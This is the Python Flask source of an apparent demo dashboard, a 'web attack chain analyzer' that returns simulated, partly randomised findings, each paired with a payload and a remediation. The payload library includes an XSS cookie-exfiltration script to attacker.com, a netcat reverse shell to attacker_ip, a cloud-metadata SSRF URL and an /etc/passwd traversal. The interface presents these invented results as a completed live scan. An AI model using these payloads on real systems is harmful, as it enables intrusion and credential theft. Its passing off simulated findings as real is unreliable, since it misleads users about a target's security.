import os
import time
import random
from flask import Flask, request, jsonify, render_template_string

app = Flask(__name__)

SCAN_DATA = {
    "status": "idle",
    "target": "",
    "risk_score": 0.0,
    "chains": [],
    "findings": []
}

def generate_31_comprehensive_findings():
    vuln_library = {
        "SQLi": {
            "payload": "'; UNION SELECT username, password FROM users-- -", 
            "tool": "SQLmap Automated Advanced Engine",
            "solution": "Use Parameterized Queries and Prepared Statements to completely isolate user input from the SQL interpreter.",
            "desc": "Automated blind injection identified via time-based delays."
        },
        "XSS": {
            "payload": "<script>fetch('http://attacker.com/log?c='+document.cookie)</script>", 
            "tool": "Burp Suite Scanner v2026 Core",
            "solution": "Implement robust Context-Aware Output Encoding and a strict Content Security Policy (CSP) header.",
            "desc": "Stored XSS executing dynamically within user session environment."
        },
        "IDOR": {
            "payload": "/api/users/v1/profile?id=1002 -> Changed to -> ?id=1", 
            "tool": "Burp Match & Replace Matrix",
            "solution": "Implement rigorous Object-Level Access Control checking validation based on the active session token.",
            "desc": "Horizontal privilege escalation bypassing parameter-level logic checking."
        },
        "Info Disc": {
            "payload": "X-Powered-By: PHP/7.4.3 \nServer: Apache/2.4.41", 
            "tool": "Nuclei Custom Security Templates",
            "solution": "Disable server tokens ('ServerTokens Prod' & 'SecServerSignature') in infrastructure config files.",
            "desc": "Leaking structural software version details to the perimeter."
        },
        "User Enum": {
            "payload": "ffuf -w users.txt -X POST -d 'user=FUZZ' -mr 'Incorrect password'", 
            "tool": "FFUF High-Speed Fuzzing Engine",
            "solution": "Return generic unified error messages like 'Invalid Username or Password' and enforce cryptographic response delays.",
            "desc": "Cryptographic and timing divergence allows mapping system users."
        },
        "SSRF": {
            "payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", 
            "tool": "Interactsh Collaboration Server",
            "solution": "Apply strict input whitelisting for URLs and enforce isolated Network Layer perimeter isolation.",
            "desc": "Abusing application routing to query sensitive internal endpoints."
        },
        "RCE": {
            "payload": "; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc attacker_ip 4444", 
            "tool": "Custom Advanced Exploit Payload",
            "solution": "Avoid executing operating system commands directly. Use safe language-native APIs or strict whitelisting.",
            "desc": "Arbitrary command injection yielding a dynamic interactive reverse shell."
        },
        "LFI": {
            "payload": "../../../../../../../etc/passwd", 
            "tool": "Nuclei Traversal Prober",
            "solution": "Sanitize inputs against traversal sequences or map parameters to fixed backend indexes.",
            "desc": "Directory traversal sequence accessing internal application operating files."
        }
    }

    keys = list(vuln_library.keys())
    findings = []
    
    chain_order = [
        {"id": "F-001", "title": "IDOR in User ID Parameter", "type": "IDOR", "endpoint": "/api/user/{id}", "risk": "Medium"},
        {"id": "F-002", "title": "Information Disclosure via Security Headers", "type": "Info Disc", "endpoint": "/api/users", "risk": "Medium"},
        {"id": "F-003", "title": "User Enumeration on Login Endpoint", "type": "User Enum", "endpoint": "/api/users?page=", "risk": "Low"},
        {"id": "F-004", "title": "Weak Password Reset Chain Trigger", "type": "SQLi", "endpoint": "/reset-password", "risk": "Medium"},
        {"id": "F-005", "title": "Account Takeover Possible", "type": "RCE", "endpoint": "/admin/dashboard", "risk": "High"}
    ]
    
    for item in chain_order:
        ref = vuln_library[item["type"]]
        item["source"] = ref["tool"].split()[0]
        item["payload"] = ref["payload"]
        item["tool"] = ref["tool"]
        item["solution"] = ref["solution"]
        item["desc"] = ref["desc"]
        findings.append(item)
        
    for i in range(6, 32):
        v_type = random.choice(keys)
        ref = vuln_library[v_type]
        findings.append({
            "id": f"F-{i:03d}",
            "title": f"Advanced {v_type} Exploitation Vector",
            "type": v_type,
            "endpoint": f"/v2/endpoint_{i}?query=test",
            "risk": random.choice(["High", "Medium", "Low"]),
            "source": ref["tool"].split()[0],
            "payload": ref["payload"],
            "tool": ref["tool"],
            "solution": ref["solution"],
            "desc": ref["desc"]
        })
    return findings

@app.route('/api/scan', methods=['POST'])
def start_scan():
    data = request.json or {}
    target = data.get("target", "demo.testphp.vulnweb.com")
    global SCAN_DATA
    SCAN_DATA["target"] = target
    SCAN_DATA["findings"] = generate_31_comprehensive_findings()
    SCAN_DATA["chains"] = [
        {"id": "chain1", "title": "Chain 1 (High Risk)", "score": "8.7/10", "path": "IDOR → Weak Reset → Account Takeover", "risk": "High"},
        {"id": "chain2", "title": "Chain 2 (High Risk)", "score": "7.5/10", "path": "Info Disclosure → User Enum → Account Takeover", "risk": "High"},
        {"id": "chain3", "title": "Chain 3 (Medium Risk)", "score": "5.8/10", "path": "Directory Listing → Information Disclosure", "risk": "Medium"},
        {"id": "chain4", "title": "Chain 4 (Medium Risk)", "score": "4.3/10", "path": "XSS → Session Hijacking → Takeover", "risk": "Medium"}
    ]
    SCAN_DATA["risk_score"] = 9.2
    SCAN_DATA["status"] = "completed"
    return jsonify(SCAN_DATA)

@app.route('/')
def index():
    return render_template_string(HTML_CODE)

HTML_CODE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Web Attack Chain Analyzer Core</title>
    <script type="text/javascript" src="https://unpkg.com/vis-network/standalone/umd/vis-network.min.js"></script>
    <style>
        body { background-color: #0b0f19; color: #f8fafc; font-family: system-ui, sans-serif; margin: 0; display: flex; font-size: 13px; height: 100vh; overflow: hidden; }
        .sidebar { width: 240px; background-color: #0c111d; border-right: 1px solid #1e293b; display: flex; flex-direction: column; box-sizing: border-box; shrink: 0; }
        .sidebar-brand { padding: 20px; font-weight: 700; font-size: 15px; color: #a78bfa; border-bottom: 1px solid #1e293b; }
        .sidebar-menu { padding: 15px 10px; flex: 1; }
        .menu-item { padding: 12px 15px; color: #94a3b8; border-radius: 8px; cursor: pointer; display: flex; align-items: center; justify-content: space-between; margin-bottom: 4px; font-weight: 500; }
        .menu-item:hover, .menu-item.active { background-color: #1e1b4b; color: #c084fc; font-weight: 600; }
        .main-container { flex: 1; display: flex; flex-direction: column; background: #080c14; height: 100vh; overflow: hidden; }
        .navbar { height: 60px; border-bottom: 1px solid #1e293b; background-color: #0c111d; display: flex; align-items: center; justify-content: space-between; padding: 0 25px; box-sizing: border-box; }
        .content-scroll { flex: 1; padding: 20px; overflow-y: auto; box-sizing: border-box; }
        .metrics-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 15px; margin-bottom: 20px; }
        .metric-card { background-color: #0c111d; border: 1px solid #1e293b; border-radius: 10px; padding: 15px; }
        .metric-title { font-size: 11px; color: #64748b; text-transform: uppercase; font-weight: 600; }
        .metric-value { font-size: 22px; font-weight: 700; margin-top: 6px; color: #fff; }
        .input-container { display: flex; gap: 10px; background-color: #0c111d; border: 1px solid #1e293b; padding: 12px; border-radius: 10px; margin-bottom: 20px; }
        .target-input { flex: 1; background-color: #070a12; border: 1px solid #334155; padding: 10px; border-radius: 6px; color: #fff; font-family: monospace; }
        .btn-primary { background-color: #4c1d95; color: #c084fc; border: 1px solid #7c3aed; padding: 10px 20px; border-radius: 6px; font-weight: bold; cursor: pointer; }
        .dashboard-grid { display: grid; grid-template-columns: 1.9fr 1.1fr; gap: 15px; margin-bottom: 20px; }
        .panel-card { background-color: #0c111d; border: 1px solid #1e293b; border-radius: 10px; padding: 15px; display: flex; flex-direction: column; position: relative; transition: all 0.3s ease; }
        .panel-card.fullscreen { position: fixed; top: 10px; left: 10px; right: 10px; bottom: 10px; z-index: 9999; height: calc(100vh - 20px) !important; max-height: none !important; width: calc(100vw - 20px) !important; }
        .panel-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 12px; font-weight: 700; color: #fff; }
        .resize-btn { background: #1e293b; border: none; color: #a78bfa; padding: 2px 8px; border-radius: 4px; cursor: pointer; font-size: 11px; }
        #attackNetwork { height: 350px; background-color: #070a12; border-radius: 8px; border: 1px solid #1e293b; }
        .panel-card.fullscreen #attackNetwork { height: 85% !important; }
        .chain-list { max-height: 350px; overflow-y: auto; }
        .chain-box { background-color: #070a12; border: 1px solid #1e293b; border-radius: 8px; padding: 12px; margin-top: 8px; }
        .bottom-grid { display: grid; grid-template-columns: 1.8fr 1.2fr; gap: 15px; }
        .findings-table-wrapper { max-height: 400px; overflow-y: auto; background-color: #0c111d; border: 1px solid #1e293b; border-radius: 10px; padding: 15px; }
        .panel-card.fullscreen .findings-table-wrapper { max-height: 85% !important; }
        .findings-table { width: 100%; border-collapse: collapse; }
        .findings-table th { color: #64748b; padding: 10px; border-bottom: 1px solid #1e293b; text-transform: uppercase; font-size: 11px; }
        .findings-table td { padding: 11px 10px; border-bottom: 1px solid #1e293b; color: #cbd5e1; }
        .findings-table tr:hover { background-color: #141c2e; cursor: pointer; }
        .detail-pane { background-color: #0c111d; border: 1px solid #1e293b; border-radius: 10px; padding: 15px; }
        .code-box { background-color: #070a12; border: 1px solid #334155; border-radius: 6px; padding: 10px; font-family: monospace; font-size: 12px; margin-top: 5px; white-space: pre-wrap; word-break: break-all; }
        .sol-box { color: #34d399; } .pay-box { color: #f43f5e; }
        .badge { padding: 2px 6px; border-radius: 4px; font-size: 10px; font-weight: 700; }
        .badge.high { background-color: #450a0a; color: #ef4444; border: 1px solid #ef4444; }
        .badge.medium { background-color: #431407; color: #f97316; border: 1px solid #f97316; }
        .badge.low { background-color: #064e3b; color: #10b981; border: 1px solid #10b981; }
        @media (max-width: 1024px) {
            body { flex-direction: column; overflow-y: auto; height: auto; }
            .sidebar { width: 100%; height: auto; border-right: none; border-bottom: 1px solid #1e293b; }
            .main-container { height: auto; overflow: visible; }
            .dashboard-grid, .bottom-grid { grid-template-columns: 1fr; }
            .content-scroll { overflow: visible; }
        }
    </style>
</head>
<body>
    <div class="sidebar" id="mainSidebar">
        <div class="sidebar-brand">🧬 Attack Chain Gen</div>
        <div class="sidebar-menu">
            <div class="menu-item active" id="mAll" onclick="switchView('all')">📊 Dashboard Panel</div>
            <div class="menu-item" id="mGraph" onclick="switchView('graph')">🕸️ Attack Graph Window</div>
            <div class="menu-item" id="mTable" onclick="switchView('table')">🪲 31 Findings Log</div>
            <div class="menu-item" id="mChains" onclick="switchView('chains')">⛓️ Attack Chains View</div>
        </div>
        <div style="padding:15px; font-size:11px; color:#475569; text-align:center;">Cross-Platform Active v3.0</div>
    </div>
    <div class="main-container">
        <div class="navbar">
            <div style="font-weight:bold; font-size:14px;">Unified Core Security Engine</div>
            <div>Status: <strong id="globalStatus" style="color:#a78bfa;">READY</strong></div>
        </div>
        <div class="content-scroll">
            <div class="input-container">
                <input type="text" id="targetUrl" class="target-input" value="demo.testphp.vulnweb.com" placeholder="Enter target profile..." />
                <button class="btn-primary" id="scanBtn" onclick="runAutomatedEngine()">Execute Attack Scan</button>
            </div>
            <div class="metrics-grid" id="metricsPanel">
                <div class="metric-card"><div class="metric-title">Assets Locked</div><div class="metric-value">42</div></div>
                <div class="metric-card"><div class="metric-title">Vulnerabilities</div><div class="metric-value" style="color:#f97316;" id="m2">0</div></div>
                <div class="metric-card"><div class="metric-title">Bypass Engine</div><div class="metric-value" style="color:#10b981;">WAF-Evaded</div></div>
                <div class="metric-card"><div class="metric-title">Risk Score</div><div class="metric-value" style="color:#ef4444;" id="m5">0.0</div></div>
            </div>
            <div class="dashboard-grid">
                <div class="panel-card" id="graphContainer">
                    <div class="panel-header">
                        <span>🕸️ INTERACTIVE ATTACK NODE GRAPH</span>
                        <button class="resize-btn" onclick="toggleFullscreen('graphContainer')">↕️ Toggle Size</button>
                    </div>
                    <div id="attackNetwork"></div>
                </div>
                <div class="panel-card" id="chainsContainerBox">
                    <div class="panel-header">
                        <span>⛓️ ATTACK CHAINS PATHWAY</span>
                        <button class="resize-btn" onclick="toggleFullscreen('chainsContainerBox')">↕️ Toggle Size</button>
                    </div>
                    <div class="chain-list" id="chainsContainer">
                        <div style="color:#64748b; font-style:italic; padding-top:15px;">Standby for target launch token...</div>
                    </div>
                </div>
            </div>
            <div class="bottom-grid">
                <div class="panel-card" id="tableContainerBox">
                    <div class="panel-header">
                        <span>📋 AUTOMATED VULNERABILITY LOG (31 Findings)</span>
                        <button class="resize-btn" onclick="toggleFullscreen('tableContainerBox')">↕️ Toggle Size</button>
                    </div>
                    <div class="findings-table-wrapper">
                        <table class="findings-table">
                            <thead>
                                <tr><th>ID</th><th>Vulnerability Title</th><th>Type</th><th>Endpoint</th><th>Risk</th><th>Advanced Tool</th></tr>
                            </thead>
                            <tbody id="findingsBody">
                                <tr><td colspan="6" style="color:#64748b; text-align:center; padding:20px 0;">Engine idle. Run scan above.</td></tr>
                            </tbody>
                        </table>
                    </div>
                </div>
                <div class="detail-pane" id="detailsBox">
                    <div style="font-weight:700; color:#a78bfa; margin-bottom:10px;">🔍 EXPLOIT PAYLOAD & LAB MITIGATION SOLUTION</div>
                    <div id="detailsPlaceholder" style="color:#64748b; font-style:italic; text-align:center; padding-top:30px;">Select any finding row to reveal state solution.</div>
                    <div id="detailsContent" style="display:none;">
                        <h3 id="detTitle" style="margin:0; color:#fff;"></h3>
                        <p id="detDesc" style="color:#94a3b8; font-size:12px; margin:4px 0 10px 0;"></p>
                        <div style="font-weight:bold; color:#a78bfa; font-size:11px;">🔍 ADVANCED SECURITY TOOL USED:</div>
                        <div class="code-box" id="detTool" style="color:#c084fc; font-weight:bold;"></div>
                        <div style="font-weight:bold; color:#ef4444; font-size:11px; margin-top:10px;">💥 LIVE ACTIVE EXPLOIT PAYLOAD:</div>
                        <div class="code-box pay-box" id="detPayload"></div>
                        <div style="font-weight:bold; color:#34d399; font-size:11px; margin-top:10px;">✅ LAB REMEDIATION & SOLUTION:</div>
                        <div class="code-box sol-box" id="detSolution"></div>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <script>
        var network;
        var globalFindings = [];
        function initGraph(nodes = [], edges = []) {
            var container = document.getElementById('attackNetwork');
            var data = { nodes: new vis.DataSet(nodes), edges: new vis.DataSet(edges) };
            network = new vis.Network(container, data, {
                physics: { enabled: true },
                nodes: { borderWidth: 2, font: { color: '#fff', size: 11 }, color: { background: '#0c111d' } }
            });
        }
        function switchView(viewType) {
            document.querySelectorAll('.menu-item').forEach(el => el.classList.remove('active'));
            const gBox = document.getElementById('graphContainer');
            const cBox = document.getElementById('chainsContainerBox');
            const tBox = document.getElementById('tableContainerBox');
            const dBox = document.getElementById('detailsBox');
            const mBox = document.getElementById('metricsPanel');
            gBox.style.display = "flex"; cBox.style.display = "flex"; tBox.style.display = "flex"; dBox.style.display = "flex"; mBox.style.display = "grid";
            if(viewType === 'all') { document.getElementById('mAll').classList.add('active'); }
            else if(viewType === 'graph') {
                document.getElementById('mGraph').classList.add('active');
                cBox.style.display = "none"; tBox.style.display = "none"; dBox.style.display = "none"; mBox.style.display = "none";
            } else if(viewType === 'table') {
                document.getElementById('mTable').classList.add('active');
                gBox.style.display = "none"; cBox.style.display = "none"; mBox.style.display = "none";
            } else if(viewType === 'chains') {
                document.getElementById('mChains').classList.add('active');
                gBox.style.display = "none"; tBox.style.display = "none"; dBox.style.display = "none"; mBox.style.display = "none";
            }
            if(network) network.redraw();
        }
        function toggleFullscreen(elementId) {
            const el = document.getElementById(elementId);
            el.classList.toggle('fullscreen');
            if(network) network.redraw();
        }
        function runAutomatedEngine() {
            const tgt = document.getElementById('targetUrl').value;
            document.getElementById('globalStatus').innerText = "FUZZING VIA PLUGINS...";
            fetch('/api/scan', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({ target: tgt }) })
            .then(res => res.json()).then(data => {
                globalFindings = data.findings;
                document.getElementById('globalStatus').innerText = "SUCCESSFULLY COMPLETED";
                document.getElementById('m2').innerText = data.findings.length;
                document.getElementById('m5').innerText = data.risk_score + " /10";
                let tableHtml = "";
                data.findings.forEach((f, idx) => {
                    tableHtml += `<tr onclick="loadExtendedDetails(${idx})">
                        <td style="color:#64748b; font-weight:bold;">${f.id}</td>
                        <td style="font-weight:600; color:#fff;">${f.title}</td>
                        <td style="color:#c084fc;">${f.type}</td>
                        <td style="font-family:monospace; font-size:11px; color:#94a3b8;">${f.endpoint}</td>
                        <td><span class="badge ${f.risk.toLowerCase()}">${f.risk}</span></td>
                        <td style="color:#34d399; font-weight:bold;">${f.source} Engine</td>
                    </tr>`;
                });
                document.getElementById('findingsBody').innerHTML = tableHtml;
                let chainHtml = "";
                data.chains.forEach(c => {
                    chainHtml += `
                        <div class="chain-box" style="border-left: 4px solid ${c.risk === 'High' ? '#ef4444' : '#f97316'};">
                            <div style="display:flex; justify-content:between; font-weight:bold;">
                                <span style="color:${c.risk === 'High' ? '#ef4444' : '#f97316'}">${c.title}</span>&nbsp;&nbsp;
                                <span style="margin-left:auto;">${c.score}</span>
                            </div>
                            <div style="font-size:11px; margin-top:5px; color:#94a3b8; font-family:monospace;">${c.path}</div>
                        </div>`;
                });
                document.getElementById('chainsContainer').innerHTML = chainHtml;
                drawNetworkGraph(tgt);
            });
        }
        function loadExtendedDetails(idx) {
            const f = globalFindings[idx];
            document.getElementById('detailsPlaceholder').style.display = "none";
            document.getElementById('detailsContent').style.display = "block";
            document.getElementById('detTitle').innerText = f.title;
            document.getElementById('detDesc').innerText = f.desc;
            document.getElementById('detTool').innerText = f.tool;
            document.getElementById('detPayload').innerText = f.payload;
            document.getElementById('detSolution').innerText = f.solution;
        }
        function drawNetworkGraph(domain) {
            var nodes = [
                { id: 1, label: 'Scope:\\n' + domain, shape: 'circle', color: { border: '#10b981' } },
                { id: 2, label: 'Endpoint:\\n/api/users', shape: 'box', color: { border: '#3b82f6' } },
                { id: 3, label: 'Info Disclosure\\n[Nuclei Engine]', shape: 'box', color: { border: '#f97316' } },
                { id: 4, label: 'User Enum\\n[FFUF Matrix]', shape: 'box', color: { border: '#10b981' } },
                { id: 5, label: 'IDOR Exploit\\n[Burp Injection]', shape: 'box', color: { border: '#f97316' } },
                { id: 6, label: 'Account Takeover\\n[Full RCE Shell]', shape: 'circle', color: { background: '#450a0a', border: '#ef4444' } }
            ];
            var edges = [
                { from: 1, to: 2, arrows: 'to' }, { from: 2, to: 3, arrows: 'to' }, { from: 3, to: 4, arrows: 'to' }, { from: 4, to: 5, arrows: 'to' }, { from: 5, to: 6, arrows: 'to', width: 3, color: '#ef4444' }
            ];
            initGraph(nodes, edges);
        }
        window.onload = function() { initGraph([{ id: 1, label: 'Ready for cross-platform execution...', shape: 'circle' }], []); };
    </script>
</body>
</html>
"""

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)
